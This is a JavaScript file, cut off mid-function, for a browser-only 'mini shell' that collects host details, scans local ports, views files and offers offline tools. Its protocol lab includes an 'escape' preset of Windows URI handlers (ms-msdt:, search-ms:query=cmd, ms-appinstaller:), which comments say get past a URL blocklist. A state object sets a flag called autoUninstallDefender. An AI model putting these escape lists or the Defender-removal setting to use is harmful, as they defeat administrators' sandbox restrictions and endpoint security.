/**
 * Web Bridge v5.0 — Stage 0 Standalone Pure-Browser Mini Shell
 *
 * Loaded ONLY when no local backend (:18999 / :18998 / :59997) is detected (or via ?mode=mini).
 * Zero dependency on styles/workbench.css, src/main.js, or templates/*.json so cold start is tiny
 * and works on EVERY OS/browser (Windows / macOS / Linux / Android / MuMu / locked-down sandboxes).
 *
 * Capabilities (100% pure browser, zero backend):
 *   1. Host / Hardware / GPU / Browser Capability Recon
 *   2. Local Port Scanner (127.0.0.1 / 10.0.2.2 / custom) + China/Global Mirror Latency Probe
 *   3. Pure-Browser Local File Viewer & Editor (File System Access API + <input>/Drag&Drop fallback
 *      + copyable file:/// explorer-free shortcuts + persistent OPFS browser workspace)
 *   4. Cross-Platform Stage 1 Mini Bootstrapper (Windows PS / Python / Linux·macOS) + auto-watch
 *      + on-demand Vault unlock + direct remote Tailscale :18999 upgrade into Full WebOS
 *   5. Pure-JS Offline Toolkit (Base64 / URL / JSON / SHA-256 / KeyGen / Clipboard)
 *   6. Pure-Browser Protocol Trigger Lab (browser-side protocol handler attempts, batch probing,
 *      focus/visibility watcher, URI compose, env self-check) — the Stage 0 entry point of the
 *      same "frontend-lab" capability that the full workbench exposes via templates/frontend-lab.json,
 *      usable before any backend exists.
 */

const runtime = window.__WEB_BRIDGE_RUNTIME__ || {
  mode: "mini",
  stage: "mini",
  baseRoot: "./",
  sourceLabel: "Stage 0 Mini",
  shortSha: "MINI",
  coords: { owner: "silencestarry1-svg", repo: "web-bridge", branch: "main" }
};

// WHATWG Fetch standard unsafe ports (browsers always block fetch/WS to these)
const UNSAFE_BROWSER_PORTS = new Set([
  1, 7, 9, 11, 13, 15, 17, 19, 20, 21, 22, 23, 25, 37, 42, 43, 53, 69, 77, 79,
  87, 95, 101, 102, 103, 104, 109, 110, 111, 113, 115, 117, 119, 123, 135, 137,
  139, 143, 161, 179, 389, 427, 465, 512, 513, 514, 515, 526, 530, 531, 532,
  540, 548, 554, 556, 563, 587, 601, 636, 989, 990, 993, 995, 1719, 1720, 1723,
  2049, 3659, 4045, 5060, 5061, 6000, 6566, 6665, 6666, 6667, 6668, 6669, 6697,
  10080
]);

const DEFAULT_SCAN_PORTS = [
  { port: 18999, label: "WebOS 主服务", kind: "wb" },
  { port: 18998, label: "Keeper 守护", kind: "wb" },
  { port: 59997, label: "TaskManager", kind: "wb" },
  { port: 7890, label: "Clash 代理", kind: "proxy" },
  { port: 7897, label: "Clash Verge", kind: "proxy" },
  { port: 10808, label: "v2rayN/SOCKS", kind: "proxy" },
  { port: 10809, label: "v2rayN HTTP", kind: "proxy" },
  { port: 9222, label: "Chrome CDP", kind: "dev" },
  { port: 3000, label: "Dev :3000", kind: "dev" },
  { port: 5173, label: "Vite :5173", kind: "dev" },
  { port: 8000, label: "HTTP :8000", kind: "dev" },
  { port: 8080, label: "Web/代理 :8080", kind: "dev" },
  { port: 8888, label: "Jupyter :8888", kind: "dev" },
  { port: 11434, label: "Ollama AI", kind: "dev" }
];

const MIRROR_TARGETS = [
  {
    id: "ghproxy",
    name: "gh-proxy.com (国内 Raw 代理)",
    url: "https://gh-proxy.com/https://raw.githubusercontent.com/silencestarry1-svg/web-bridge/main/templates/manifest.json",
    basePrefix: "https://gh-proxy.com/https://raw.githubusercontent.com/silencestarry1-svg/web-bridge/main/",
    mode: "cors"
  },
  {
    id: "fastly",
    name: "fastly.jsdelivr.net (CDN)",
    url: "https://fastly.jsdelivr.net/gh/silencestarry1-svg/web-bridge@main/templates/manifest.json",
    basePrefix: "https://fastly.jsdelivr.net/gh/silencestarry1-svg/web-bridge@main/",
    mode: "cors"
  },
  {
    id: "gcore",
    name: "gcore.jsdelivr.net (国内优化 CDN)",
    url: "https://gcore.jsdelivr.net/gh/silencestarry1-svg/web-bridge@main/templates/manifest.json",
    basePrefix: "https://gcore.jsdelivr.net/gh/silencestarry1-svg/web-bridge@main/",
    mode: "cors"
  },
  {
    id: "ghproxynet",
    name: "ghproxy.net (国内备用代理)",
    url: "https://ghproxy.net/https://raw.githubusercontent.com/silencestarry1-svg/web-bridge/main/templates/manifest.json",
    basePrefix: "https://ghproxy.net/https://raw.githubusercontent.com/silencestarry1-svg/web-bridge/main/",
    mode: "cors"
  },
  {
    id: "nju",
    name: "mirror.nju.edu.cn (南大镜像)",
    url: "https://mirror.nju.edu.cn/",
    basePrefix: "",
    mode: "no-cors"
  },
  {
    id: "tailscale",
    name: "pkgs.tailscale.com (官方源)",
    url: "https://pkgs.tailscale.com/stable/",
    basePrefix: "",
    mode: "no-cors"
  },
  {
    id: "github",
    name: "raw.githubusercontent.com (直连)",
    url: "https://raw.githubusercontent.com/silencestarry1-svg/web-bridge/main/templates/manifest.json",
    basePrefix: "https://raw.githubusercontent.com/silencestarry1-svg/web-bridge/main/",
    mode: "cors"
  }
];

function esc(v) {
  return String(v ?? "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;");
}

function fmtBytes(b) {
  const n = Number(b) || 0;
  if (n < 1024) return `${n} B`;
  if (n < 1024 * 1024) return `${(n / 1024).toFixed(1)} KB`;
  if (n < 1024 * 1024 * 1024) return `${(n / (1024 * 1024)).toFixed(2)} MB`;
  return `${(n / (1024 * 1024 * 1024)).toFixed(2)} GB`;
}

async function copySafe(text) {
  const str = String(text ?? "");
  if (navigator.clipboard && typeof navigator.clipboard.writeText === "function") {
    try {
      await navigator.clipboard.writeText(str);
      return true;
    } catch (_) {}
  }
  try {
    const ta = document.createElement("textarea");
    ta.value = str;
    ta.setAttribute("readonly", "readonly");
    ta.style.cssText = "position:fixed;left:0;top:0;width:2px;height:2px;opacity:0;pointer-events:none";
    document.body.appendChild(ta);
    try { ta.focus({ preventScroll: true }); } catch (_) { ta.focus(); }
    ta.select();
    try { ta.setSelectionRange(0, str.length); } catch (_) {}
    const ok = document.execCommand("copy");
    document.body.removeChild(ta);
    return Boolean(ok);
  } catch (_) {
    return false;
  }
}

let toastTimer = null;
function toast(msg, ms = 2600) {
  if (isMiniInactive()) return;
  let el = document.getElementById("wb-mini-toast");
  if (!el) {
    el = document.createElement("div");
    el.id = "wb-mini-toast";
    el.className = "wbm-toast";
    document.body.appendChild(el);
  }
  el.textContent = msg;
  el.style.display = "block";
  clearTimeout(toastTimer);
  toastTimer = setTimeout(() => {
    el.style.display = "none";
  }, ms);
}

function detectPlatform() {
  const ua = navigator.userAgent || "";
  const plat = (navigator.userAgentData && navigator.userAgentData.platform) || navigator.platform || "";
  const hasTouch = navigator.maxTouchPoints > 0;
  let os = "unknown";
  let osLabel = "Unknown OS";
  if (/Android|MuMu|Adr/i.test(ua) || (hasTouch && /Linux/i.test(ua) && !/Windows NT/i.test(ua))) {
    os = "android";
    osLabel = /MuMu/i.test(ua) ? "Android (MuMu 模拟器)" : "Android / 移动端";
  } else if (/Win/i.test(plat) || /Windows/i.test(ua)) {
    os = "windows";
    osLabel = "Windows";
  } else if (/Mac|iPhone|iPad/i.test(plat) || /Macintosh/i.test(ua)) {
    os = /iPhone|iPad/i.test(ua) ? "ios" : "macos";
    osLabel = os === "ios" ? "iOS / iPadOS" : "macOS";
  } else if (/Linux|X11/i.test(plat) || /Linux/i.test(ua)) {
    os = "linux";
    osLabel = "Linux";
  }
  const m = ua.match(/(Edg|Chrome|Firefox|Safari|OPR)\/([\d.]+)/);
  const browser = m ? `${m[1] === "Edg" ? "Edge" : m[1]} ${m[2]}` : "WebView";
  return { os, osLabel, browser, ua, isMuMu: os === "android" };
}

function probeGpuInfo() {
  try {
    const canvas = document.createElement("canvas");
    const gl = canvas.getContext("webgl") || canvas.getContext("experimental-webgl");
    if (!gl) return { supported: false, vendor: "-", renderer: "WebGL 不可用" };
    const ext = gl.getExtension("WEBGL_debug_renderer_info");
    if (ext) {
      return {
        supported: true,
        vendor: gl.getParameter(ext.UNMASKED_VENDOR_WEBGL) || "-",
        renderer: gl.getParameter(ext.UNMASKED_RENDERER_WEBGL) || "-"
      };
    }
    return {
      supported: true,
      vendor: gl.getParameter(gl.VENDOR) || "-",
      renderer: gl.getParameter(gl.RENDERER) || "-"
    };
  } catch (err) {
    return { supported: false, vendor: "-", renderer: String(err.message || err) };
  }
}

function collectBrowserRecon() {
  const plat = detectPlatform();
  const gpu = probeGpuInfo();
  let isCrossOriginIframe = false;
  try {
    isCrossOriginIframe = window.self !== window.top;
  } catch (_) {
    isCrossOriginIframe = true;
  }
  const caps = [
    { name: "HTTPS 安全上下文", ok: Boolean(window.isSecureContext), tip: window.isSecureContext ? "支持 WebCrypto / 剪贴板" : "非 HTTPS：部分高级 API 受限" },
    { name: "WebCrypto", ok: Boolean(window.crypto && window.crypto.subtle), tip: "原生 AES-GCM / SHA-256" },
    { name: "File System Access", ok: typeof window.showDirectoryPicker === "function", tip: "可免后端读写本地选中目录" },
    { name: "OPFS 私有存储", ok: Boolean(navigator.storage && typeof navigator.storage.getDirectory === "function"), tip: "浏览器内持久化虚拟工作区" },
    { name: "Clipboard API", ok: Boolean(navigator.clipboard && navigator.clipboard.writeText), tip: "现代剪贴板读写（有回退方案）" },
    { name: "WebRTC", ok: typeof window.RTCPeerConnection === "function", tip: "本地网络/ICE 能力" },
    { name: "WebGL / GPU", ok: gpu.supported, tip: gpu.renderer },
    { name: "非跨源 iframe", ok: !isCrossOriginIframe, tip: isCrossOriginIframe ? "处于跨源 iframe，访问 127.0.0.1 可能受限" : "顶层窗口运行" }
  ];
  return {
    ...plat,
    gpu,
    isCrossOriginIframe,
    cores: navigator.hardwareConcurrency || "-",
    memoryGb: navigator.deviceMemory ? `~${navigator.deviceMemory} GB` : "浏览器隐藏",
    screen: `${screen.width}×${screen.height} (@${window.devicePixelRatio || 1}x)`,
    viewport: `${window.innerWidth}×${window.innerHeight}`,
    lang: navigator.language || "-",
    tz: (() => { try { return Intl.DateTimeFormat().resolvedOptions().timeZone; } catch (_) { return "-"; } })(),
    online: navigator.onLine,
    origin: location.origin,
    protocol: location.protocol,
    caps
  };
}

// Pure-JS SHA-256 fallback (works even on non-HTTPS HTTP origins where crypto.subtle is unavailable!)
function sha256HexSync(str) {
  const bytes = new TextEncoder().encode(String(str ?? ""));
  const K = new Uint32Array([
    0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
    0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
    0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
    0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
    0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
    0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
    0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
    0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
  ]);
  const H = new Uint32Array([
    0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19
  ]);
  const bitLen = bytes.length * 8;
  const padLen = ((bytes.length + 9 + 63) & ~63);
  const buf = new Uint8Array(padLen);
  buf.set(bytes);
  buf[bytes.length] = 0x80;
  const view = new DataView(buf.buffer);
  view.setUint32(padLen - 8, Math.floor(bitLen / 0x100000000), false);
  view.setUint32(padLen - 4, bitLen >>> 0, false);
  const W = new Uint32Array(64);
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  for (let off = 0; off < padLen; off += 64) {
    for (let i = 0; i < 16; i++) W[i] = view.getUint32(off + i * 4, false);
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(W[i - 15], 7) ^ rotr(W[i - 15], 18) ^ (W[i - 15] >>> 3);
      const s1 = rotr(W[i - 2], 17) ^ rotr(W[i - 2], 19) ^ (W[i - 2] >>> 10);
      W[i] = (W[i - 16] + s0 + W[i - 7] + s1) >>> 0;
    }
    let [a, b, c, d, e, f, g, h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e, 6) ^ rotr(e, 11) ^ rotr(e, 25);
      const ch = (e & f) ^ (~e & g);
      const t1 = (h + S1 + ch + K[i] + W[i]) >>> 0;
      const S0 = rotr(a, 2) ^ rotr(a, 13) ^ rotr(a, 22);
      const maj = (a & b) ^ (a & c) ^ (b & c);
      const t2 = (S0 + maj) >>> 0;
      h = g; g = f; f = e; e = (d + t1) >>> 0; d = c; c = b; b = a; a = (t1 + t2) >>> 0;
    }
    H[0] = (H[0] + a) >>> 0; H[1] = (H[1] + b) >>> 0; H[2] = (H[2] + c) >>> 0; H[3] = (H[3] + d) >>> 0;
    H[4] = (H[4] + e) >>> 0; H[5] = (H[5] + f) >>> 0; H[6] = (H[6] + g) >>> 0; H[7] = (H[7] + h) >>> 0;
  }
  return Array.from(H).map((x) => x.toString(16).padStart(8, "0")).join("");
}

function utf8ToBase64(str) {
  const bytes = new TextEncoder().encode(String(str ?? ""));
  let bin = "";
  for (let i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
  return btoa(bin);
}

function base64ToUtf8(b64) {
  const bin = atob(String(b64 || "").trim());
  const bytes = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
  return new TextDecoder().decode(bytes);
}

function injectMiniStyles() {
  if (document.getElementById("wb-mini-style")) return;
  const style = document.createElement("style");
  style.id = "wb-mini-style";
  style.textContent = `
    :root {
      --m-bg: #f1f5f9; --m-card: #ffffff; --m-border: #e2e8f0; --m-border-strong: #cbd5e1;
      --m-text: #0f172a; --m-sub: #475569; --m-muted: #64748b;
      --m-primary: #2563eb; --m-green: #059669; --m-amber: #d97706; --m-red: #dc2626;
      --m-mono: Consolas, "Cascadia Mono", ui-monospace, SFMono-Regular, Menlo, monospace;
    }
    * { box-sizing: border-box; }
    body { margin: 0; background: var(--m-bg); color: var(--m-text); font: 13.5px/1.55 -apple-system, BlinkMacSystemFont, "Segoe UI", "Microsoft YaHei", sans-serif; }
    .wbm-shell { min-height: 100vh; display: flex; flex-direction: column; }
    .wbm-header {
      background: #0f172a; color: #f8fafc; padding: 10px 16px;
      display: flex; align-items: center; justify-content: space-between; gap: 10px; flex-wrap: wrap;
      border-bottom: 1px solid #1e293b; position: sticky; top: 0; z-index: 40;
    }
    .wbm-brand { display: flex; align-items: center; gap: 8px; flex-wrap: wrap; }
    .wbm-logo {
      width: 28px; height: 28px; border-radius: 7px; background: linear-gradient(135deg,#2563eb,#0ea5e9);
      display: flex; align-items: center; justify-content: center; font-weight: 800; font-size: 12px; color: #fff;
    }
    .wbm-pill { display: inline-flex; align-items: center; gap: 4px; padding: 2px 8px; border-radius: 999px; font-size: 11px; font-weight: 600; }
    .wbm-pill.dark { background: #1e293b; color: #93c5fd; border: 1px solid #334155; }
    .wbm-pill.ok { background: #dcfce7; color: #166534; border: 1px solid #bbf7d0; }
    .wbm-pill.warn { background: #fef3c7; color: #92400e; border: 1px solid #fde68a; }
    .wbm-pill.bad { background: #fee2e2; color: #991b1b; border: 1px solid #fecaca; }
    .wbm-pill.gray { background: #f1f5f9; color: #475569; border: 1px solid #e2e8f0; }
    .wbm-conn-bar { display: flex; align-items: center; gap: 6px; flex-wrap: wrap; }
    .wbm-conn-input {
      height: 30px; width: 215px; padding: 0 9px; border-radius: 7px; border: 1px solid #334155;
      background: #1e293b; color: #f8fafc; font-family: var(--m-mono); font-size: 12px;
    }
    .wbm-conn-input:focus { outline: none; border-color: #3b82f6; }
    .wbm-btn {
      display: inline-flex; align-items: center; justify-content: center; gap: 5px;
      height: 30px; padding: 0 11px; border-radius: 7px; border: 1px solid var(--m-border-strong);
      background: #fff; color: var(--m-text); font-size: 12px; font-weight: 600; cursor: pointer;
      text-decoration: none; white-space: nowrap;
    }
    .wbm-btn:hover { background: #f8fafc; }
    .wbm-btn:disabled { opacity: .55; cursor: not-allowed; }
    .wbm-btn.primary { background: var(--m-primary); border-color: var(--m-primary); color: #fff; }
    .wbm-btn.primary:hover { background: #1d4ed8; }
    .wbm-btn.green { background: var(--m-green); border-color: var(--m-green); color: #fff; }
    .wbm-btn.green:hover { background: #047857; }
    .wbm-btn.dark { background: #1e293b; border-color: #334155; color: #e2e8f0; }
    .wbm-btn.dark:hover { background: #334155; }
    .wbm-btn.xs { height: 25px; padding: 0 8px; font-size: 11.5px; }
    .wbm-tabs {
      background: #fff; border-bottom: 1px solid var(--m-border); padding: 0 16px;
      display: flex; align-items: center; gap: 4px; overflow-x: auto;
    }
    .wbm-tab {
      border: none; background: transparent; padding: 11px 14px; font-size: 13px; font-weight: 600;
      color: var(--m-sub); cursor: pointer; border-bottom: 2px solid transparent; white-space: nowrap;
    }
    .wbm-tab.active { color: var(--m-primary); border-bottom-color: var(--m-primary); }
    .wbm-main { max-width: 1140px; width: 100%; margin: 0 auto; padding: 14px 16px 36px; display: flex; flex-direction: column; gap: 14px; }
    .wbm-banner {
      background: #eff6ff; border: 1px solid #bfdbfe; color: #1e40af; border-radius: 10px;
      padding: 10px 14px; display: flex; align-items: center; justify-content: space-between; gap: 10px; flex-wrap: wrap; font-size: 12.5px;
    }
    .wbm-banner.green { background: #ecfdf5; border-color: #6ee7b7; color: #065f46; }
    .wbm-card { background: var(--m-card); border: 1px solid var(--m-border); border-radius: 11px; padding: 14px 16px; }
    .wbm-card-head { display: flex; align-items: center; justify-content: space-between; gap: 8px; flex-wrap: wrap; margin-bottom: 10px; }
    .wbm-card h3 { margin: 0; font-size: 14.5px; }
    .wbm-grid2 { display: grid; grid-template-columns: repeat(auto-fit, minmax(320px, 1fr)); gap: 14px; }
    .wbm-kv { display: grid; grid-template-columns: 115px 1fr; gap: 5px 10px; font-size: 12.5px; }
    .wbm-kv .k { color: var(--m-muted); }
    .wbm-kv .v { font-family: var(--m-mono); word-break: break-all; }
    .wbm-caps { display: flex; flex-wrap: wrap; gap: 6px; margin-top: 10px; }
    .wbm-port-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(210px, 1fr)); gap: 8px; margin-top: 10px; }
    .wbm-port-tile {
      border: 1px solid var(--m-border); border-radius: 8px; padding: 8px 10px; background: #f8fafc;
      display: flex; flex-direction: column; gap: 4px;
    }
    .wbm-port-tile.open { border-color: #6ee7b7; background: #f0fdf4; }
    .wbm-port-tile.maybe { border-color: #fcd34d; background: #fffbeb; }
    .wbm-port-tile.blocked { border-color: #cbd5e1; background: #f1f5f9; opacity: .82; }
    .wbm-pre {
      margin: 0; background: #0f172a; color: #e2e8f0; border-radius: 8px; padding: 10px 12px;
      font-family: var(--m-mono); font-size: 12px; line-height: 1.5; overflow: auto;
      white-space: pre-wrap; word-break: break-all; user-select: text; -webkit-user-select: text;
    }
    .wbm-input, .wbm-textarea {
      width: 100%; border: 1px solid var(--m-border-strong); border-radius: 7px; padding: 7px 10px;
      font-family: var(--m-mono); font-size: 12.5px; background: #fff; color: var(--m-text);
    }
    .wbm-textarea { min-height: 130px; resize: vertical; line-height: 1.5; }
    .wbm-drop {
      border: 2px dashed #93c5fd; background: #f8fbff; border-radius: 10px; padding: 14px;
      text-align: center; color: var(--m-sub); font-size: 12.5px; transition: background .12s;
    }
    .wbm-drop.over { background: #dbeafe; border-color: #2563eb; }
    .wbm-file-split { display: grid; grid-template-columns: 270px 1fr; gap: 12px; margin-top: 10px; }
    .wbm-file-list { border: 1px solid var(--m-border); border-radius: 8px; max-height: 360px; overflow-y: auto; background: #f8fafc; }
    .wbm-file-row {
      padding: 6px 9px; border-bottom: 1px solid var(--m-border); display: flex; align-items: center;
      justify-content: space-between; gap: 6px; cursor: pointer; font-size: 12px;
    }
    .wbm-file-row:hover { background: #eff6ff; }
    .wbm-file-row.active { background: #dbeafe; font-weight: 600; }
    .wbm-toast {
      position: fixed; top: 58px; left: 50%; transform: translateX(-50%); background: #0f172a; color: #fff;
      border: 1px solid #334155; padding: 8px 16px; border-radius: 999px; font-size: 12.5px; font-weight: 600;
      z-index: 9999; pointer-events: none; box-shadow: 0 8px 20px rgba(0,0,0,.28);
    }
    @media (max-width: 780px) {
      .wbm-file-split { grid-template-columns: 1fr; }
      .wbm-conn-input { width: 165px; }
    }
  `;
  document.head.appendChild(style);
}

// ── State ───────────────────────────────────────────────────────────────────
const recon = collectBrowserRecon();
let activeTab = (typeof location !== "undefined" && location.hash === "#protocol") ? "protocol" : "recon"; // "recon" | "bootstrap" | "files" | "tools" | "protocol"
let remoteInput = (() => {
  try {
    const saved = JSON.parse(localStorage.getItem("web_bridge_v3_state") || "{}");
    if (saved && saved.agentBaseUrl) return saved.agentBaseUrl;
  } catch (_) {}
  return recon.isMuMu ? "http://10.0.2.2:18999" : "http://127.0.0.1:18999";
})();
let storageQuotaText = "检测中...";

// Port scanner state
let scanHost = recon.isMuMu ? "10.0.2.2" : "127.0.0.1";
let customPortsText = "";
let scanningPorts = false;
let portResults = []; // [{ port, label, kind, status, ms, detail }]

// Mirror speed state
let probingMirrors = false;
let mirrorResults = []; // [{ id, name, basePrefix, ok, ms, version, err }]
let fastestMirrorBase = "https://gh-proxy.com/https://raw.githubusercontent.com/silencestarry1-svg/web-bridge/main/";

// Bootstrap & Stage 0 Rocket Orchestration state
let bootOsTab = recon.os === "windows" ? "win-ps" : recon.os === "macos" || recon.os === "linux" ? "unix" : "win-ps";
let bootPort = 18999;
let watchTimer = null;
let watchAttempts = 0;
let discoveredBackend = null; // { url, type: "webos"|"keeper"|"taskmanager", detail }
let vaultStatus = { unlocked: false, summary: "", error: "" };
let rocketPhase = "probing"; // "probing" | "stay_mini" | "igniting_59997" | "watching_keeper" | "upgrading"
let rocketDetail = "Stage 0 正在探测本机后端端口 (:18999 / :18998 / :59997)...";
let rocketLogText = "";
let autoBootPolicy = { repoEnabled: true, autoUninstallDefender: true, userEnabled: true, loaded: false };
try {
  const savedSt = JSON.parse(localStorage.getItem("web_bridge_v3_state") || "{}");
  if (savedSt && savedSt.autoBootOn59997 === false) autoBootPolicy.userEnabled = false;
} catch (_) {}
let keeperKickSent = false;

// Pure-browser File Manager state
let fsSourceLabel = "";
let fsDirHandle = null;
let fsDirStack = []; // [{ name, handle }]
let fsEntries = []; // [{ name, kind: "file"|"dir", size, handle, fileObj, relPath }]
let fsSelected = null; // { name, kind, size, handle, fileObj, content, isBinary, objectUrl, writable }
let opfsFiles = []; // [{ name, size }]
let opfsMode = false;

// Offline Tools state
let toolInput = "";
let toolOutput = "";
let toolMode = "b64enc";

// Protocol Lab state (pure browser, no backend) — Stage 0 entry for real-world protocol escape testing
const PROTO_PRESETS = {
  escape: {
    label: "⭐ 高频逃逸精选",
    items: [
      "ms-settings:",
      "ms-settings:windowsupdate",
      "ms-windows-store://home",
      "search-ms:",
      "search-ms:query=cmd",
      "ms-msdt:",
      "ms-appinstaller:",
      "ms-officecmd:",
      "ms-cxh:",
      "ms-cxh-full:",
      "ms-quick-assist:",
      "ms-remoteassistance:",
      "ms-launchremotedesktop:",
      "ms-rdx-document:",
      "ms-mmsys:",
      "ms-help:",
      "ms-contact-support:",
      "ms-actioncenter:",
      "ms-availablenetworks:",
      "windowsdefender:",
      "shell:StartMenu",
      "shell:desktop",
      "microsoft-edge:http://127.0.0.1:18999/",
      "ldap:",
      "mhtml:",
      "res:"
    ]
  },
  windows: {
    label: "🪟 Windows 系统内置",
    items: [
      "ms-settings:",
      "ms-settings:appsfeatures",
      "ms-settings:network-proxy",
      "ms-settings:developers",
      "ms-settings:privacy",
      "ms-settings:accounts",
      "ms-windows-store://home",
      "ms-windows-store://pdp/?ProductId=9N8G5RFZ9XK3",
      "ms-calculator:",
      "ms-clock:",
      "ms-paint:",
      "ms-photos:",
      "ms-screenclip:",
      "ms-screensketch:",
      "ms-clipchamp:",
      "ms-get-started:",
      "ms-people:",
      "ms-phone:",
      "ms-projection:",
      "ms-search:",
      "ms-feedback-hub:",
      "ms-gamingoverlay:",
      "ms-xbox-live-games:",
      "ms-whiteboard-cmd:",
      "ms-todo:",
      "bingmaps:",
      "bingweather:",
      "windowsdefender:"
    ]
  },
  office: {
    label: "📄 Office / Edge / 邮件",
    items: [
      "mailto:test@example.com",
      "ms-outlook:",
      "msteams:",
      "ms-word:",
      "ms-excel:",
      "ms-powerpoint:",
      "ms-visio:",
      "ms-access:",
      "ms-project:",
      "ms-publisher:",
      "onenote:",
      "ms-officecmd:",
      "microsoft-edge:",
      "ms-edge:",
      "read:",
      "webcal:",
      "tel:10000",
      "sms:10000"
    ]
  },
  dev: {
    label: "💻 开发 / 终端 / 远程",
    items: [
      "vscode:",
      "vscode-insiders:",
      "cursor:",
      "windsurf:",
      "antigravity:",
      "jetbrains:",
      "github-desktop:",
      "x-github-client:",
      "git-client:",
      "wt:",
      "ssh://127.0.0.1",
      "sftp://127.0.0.1",
      "telnet://127.0.0.1",
      "rdp://127.0.0.1",
      "vnc://127.0.0.1",
      "ftp://127.0.0.1",
      "file:///C:/",
      "docker-desktop:",
      "postman:",
      "obsidian:"
    ]
  },
  apps: {
    label: "💬 常用应用 / 远控 / 代理",
    items: [
      "weixin:",
      "wechat:",
      "mqqapi:",
      "tencent://",
      "tim:",
      "dingtalk:",
      "feishu:",
      "lark:",
      "wxwork:",
      "wework:",
      "slack:",
      "discord:",
      "tg:",
      "zoommtg:",
      "wemeet:",
      "anydesk:",
      "todesk:",
      "sunlogin:",
      "teamviewer10:",
      "rustdesk:",
      "clash:",
      "clash-verge:",
      "v2rayn:",
      "tailscale:",
      "lightwan:",
      "uu:",
      "uu-agent:",
      "wegame:",
      "battlenet:",
      "com.epicgames.launcher:",
      "nvidiaapp:",
      "wgc360:",
      "xbox:",
      "uplay:",
      "rockstar:",
      "mumu:",
      "steam:",
      "epicgames:",
      "spotify:",
      "vmware:",
      "vmrc:",
      "citrix:"
    ]
  }
};
function getPresetSchemes(key) {
  if (key === "all") {
    const seen = new Set();
    const out = [];
    for (const k of Object.keys(PROTO_PRESETS)) {
      for (const u of PROTO_PRESETS[k].items) {
        if (!seen.has(u)) {
          seen.add(u);
          out.push(u);
        }
      }
    }
    return out;
  }
  return (PROTO_PRESETS[key] && PROTO_PRESETS[key].items) || PROTO_PRESETS.escape.items;
}
const DEFAULT_PROTO_SCHEMES = PROTO_PRESETS.escape.items.join("\n");
let protoUri = "ms-settings:";
let protoMethod = "popup-reuse"; // popup-reuse (1 reused mini window: NEVER overwrites tool page, survives URLBlocklist!) | tab-reuse | a-smart | iframe
let protoRunnerWin = null;
let protoWaitMs = 1800;
let protoSchemesText = DEFAULT_PROTO_SCHEMES;
let protoIntervalMs = 700;
let protoComposeScheme = "ms-msdt:";
let protoComposePayload = "";
let protoComposeEncode = false;
let protoComposeCopy = true;
let protoComposeOpen = false;
let protoLog = ""; // append-only output of the latest run
let protoBusy = false; // true while a trigger/batch run is observing focus
let protoAutoRunning = false; // true while auto-loop batch is running
let protoAutoAbort = false;
let protoLastVerdict = ""; // short tag of the latest run, shown as a pill
let protoMatrixResults = {}; // uri -> { tag, blurDelta, ok }
let protoBatch = {
  list: [],
  idx: 0,
  results: [], // [{ uri, tag, detail }]
  armed: false,
  header: ""
};

const rootEl = document.getElementById("app");
let miniUnmounted = false;
const miniAbortCtrl = typeof AbortController !== "undefined" ? new AbortController() : null;

function isMiniInactive() {
  return (
    miniUnmounted ||
    Boolean(window.__WEB_BRIDGE_FULL_MOUNTED__) ||
    Boolean(window.__WEB_BRIDGE_RUNTIME__ && window.__WEB_BRIDGE_RUNTIME__.stage === "full")
  );
}

function unmountMini() {
  if (miniUnmounted) return;
  miniUnmounted = true;
  if (watchTimer) {
    clearInterval(watchTimer);
    watchTimer = null;
  }
  try {
    if (miniAbortCtrl && !miniAbortCtrl.signal.aborted) miniAbortCtrl.abort();
  } catch (_) {}
  clearTimeout(toastTimer);
  const t = document.getElementById("wb-mini-toast");
  if (t) t.remove();
}

function requestUpgradeToFull(opts) {
  if (isMiniInactive()) return;
  unmountMini();
  if (typeof runtime.upgradeToFull === "function") {
    runtime.upgradeToFull(opts || {});
  } else if (opts && opts.agentBaseUrl) {
    location.href = String(opts.agentBaseUrl).replace(/\/+$/, "") + "/";
  } else {
    const u = new URL(location.href);
    u.searchParams.set("mode", "full");
    location.href = u.toString();
  }
}

runtime._unmountMini = unmountMini;

// ── Network Probes ──────────────────────────────────────────────────────────
async function probeSinglePort(host, port, label, kind) {
  if (UNSAFE_BROWSER_PORTS.has(Number(port))) {
    return {
      port,
      label,
      kind,
      status: "blocked",
      ms: 0,
      detail: "WHATWG 浏览器禁访端口"
    };
  }
  const base = `http://${host}:${port}`;
  const t0 = performance.now();

  // First try structured JSON health for known Web Bridge ports
  if (port === 18999 || port === 18998) {
    const path = port === 18999 ? "/api/health" : "/api/keeper/status";
    const ctrl = new AbortController();
    const timer = setTimeout(() => ctrl.abort(), 1600);
    try {
      const r = await fetch(base + path, { mode: "cors", cache: "no-store", signal: ctrl.signal });
      clearTimeout(timer);
      const ms = Math.round(performance.now() - t0);
      if (r.ok) {
        const d = await r.json().catch(() => ({}));
        return {
          port,
          label,
          kind,
          status: "open",
          ms,
          detail: port === 18999 ? `WebOS v${d.version || "?"} (${d.hostname || host})` : `Keeper v${d.version || "?"}`,
          wbType: port === 18999 ? "webos" : "keeper",
